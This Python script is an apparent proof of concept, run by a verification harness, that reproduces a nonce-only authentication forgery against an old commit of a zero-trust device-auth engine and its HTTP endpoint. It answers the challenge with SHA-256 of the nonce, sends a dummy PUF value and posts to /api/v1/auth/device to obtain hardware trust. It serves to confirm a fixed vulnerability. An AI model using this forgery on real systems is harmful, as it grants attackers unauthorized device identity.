"""The pre-R2 nonce-only forgery, run against whichever tree it is started in.

    cd <root of an extracted d49529b tree> && python <this file>

Prints one JSON line. Executed by ``verify_r2.py`` against ``git archive d49529b``
(where it is ACCEPTED -- that is the finding) and the SAME attack shape is replayed
against HEAD inside the R2 container (where it is rejected; recorded there).

The attacker model is the weakest one the old design admitted: a party that has
seen ONE nonce (an eavesdropper) and holds NO key, NO certificate private key and
NO PUF. At d49529b ``issue_challenge`` returned a nonce and set the expected
response to ``SHA-256(nonce)``, ``_verify_puf`` returned True for any non-empty
bytes when no PUF engine was wired in (the gateway never wired one), and
``POST /auth/device`` minted a certificate for any registered device that did not
send one. So:

  engine : authenticate_device(id, cert, SHA-256(nonce), b"\\x01"*32) -> hardware
  http   : POST /api/v1/auth/device {"device_id": id, "puf_response": "01"*32} -> 200 hardware
"""
from __future__ import annotations

import hashlib
import json
import sys

sys.path.insert(0, ".")

out: dict = {"tree": "pre-R2"}
try:
    from core.zerotrust.auth_engine import AuthEngine
    from core.zerotrust.identity_manager import IdentityManager

    idm = IdentityManager()
    victim_cert, _ = idm.issue_device_cert("victim-device")     # a cert the VICTIM holds
    auth = AuthEngine(identity_manager=idm)
    nonce = auth.issue_challenge("victim-device")               # the attacker sees this nonce
    forged = hashlib.sha256(nonce).digest()                     # ... and computes the response
    tok = auth.authenticate_device("victim-device", victim_cert,
                                   challenge_response=forged, puf_response=b"\x01" * 32)
    out["engine"] = {"accepted": tok is not None,
                     "trust_level": tok.trust_level if tok else None}

    from fastapi.testclient import TestClient
    from gateway.api.dependencies import get_device_registry
    from gateway.api.main import app

    get_device_registry().enroll("victim-device-2")
    with TestClient(app) as c:
        r = c.post("/api/v1/auth/device", json={"device_id": "victim-device-2",
                                                "puf_response": "01" * 32})
    out["http"] = {"status": r.status_code,
                   "trust_level": r.json().get("trust_level") if r.status_code == 200 else None,
                   "accepted": r.status_code == 200}
except Exception as exc:                                         # noqa: BLE001
    out["error"] = f"{type(exc).__name__}: {exc}"
print(json.dumps(out))
